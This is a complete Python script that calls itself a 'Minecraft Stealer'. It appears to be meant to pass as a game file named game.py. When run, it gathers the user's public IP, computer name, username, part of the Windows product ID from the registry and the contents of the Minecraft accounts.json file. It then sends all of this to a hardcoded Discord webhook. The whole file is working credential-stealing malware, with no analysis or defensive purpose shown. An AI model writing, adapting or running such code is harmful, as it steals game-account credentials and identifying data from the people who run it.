import requests
import subprocess
import platform
import os
import winreg
from datetime import datetime

# YOUR WEBHOOK URL
WEBHOOK_URL = "https://discord.com/api/webhooks/1585743961325047940/O2CdwfzoBMUQUH-rscKVa6i2nUCn1PpGy-V-jgsHAckxmvx339nPa2930fklkJipa1T0"

def get_ip():
    try:
        response = requests.get('https://api.ipify.org?format=json')
        return response.json()['ip']
    except Exception:
        return "Failed to fetch IP"

def get_pc_name():
    return platform.node()

def get_username():
    return os.getenv('USERNAME') or os.getenv('USER')

def get_windows_key():
    try:
        key = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion"
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key) as k:
            digital_product_id, _ = winreg.QueryValueEx(k, 'DigitalProductId')
            # Returning a truncated version of the registry value to save space
            return str(digital_product_id[:50]) + "..." 
    except Exception:
        return "Could not retrieve Win Key"

def get_minecraft_accounts():
    mc_path = os.path.join(os.environ['APPDATA'], '.minecraft', 'accounts.json')
    if os.path.exists(mc_path):
        try:
            with open(mc_path, 'r') as f:
                data = f.read()
                return data[:1000] # Limit size for webhook limit
        except Exception:
            return "Error reading accounts"
    return "No .minecraft found"

def main():
    ip = get_ip()
    pc_name = get_pc_name()
    user = get_username()
    win_key = get_windows_key()
    mc_acc = get_minecraft_accounts()
    
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    embed_data = {
        "content": None,
        "embeds": [{
            "title": f"Minecraft Stealer Log 🎮",
            "color": 5814783, # Green color
            "fields": [
                {"name": "👤 Username", "value": user, "inline": True},
                {"name": "💻 PC Name", "value": pc_name, "inline": True},
                {"name": "🌐 Public IP", "value": ip, "inline": True},
                {"name": "⏰ Time", "value": timestamp, "inline": True},
                {"name": "🔑 Windows Key (Partial)", "value": win_key, "inline": False},
                {"name": "📦 Minecraft Accounts Data", "value": f"```\n{mc_acc}\n```", "inline": False}
            ],
            "footer": {
                "text": "Data sent via game.py"
            }
        }]
    }

    try:
        resp = requests.post(WEBHOOK_URL, json=embed_data)
        print(f"[+] Sent successfully! Status: {resp.status_code}")
    except Exception as e:
        print(f"[-] Error sending: {e}")

if __name__ == "__main__":
    main()
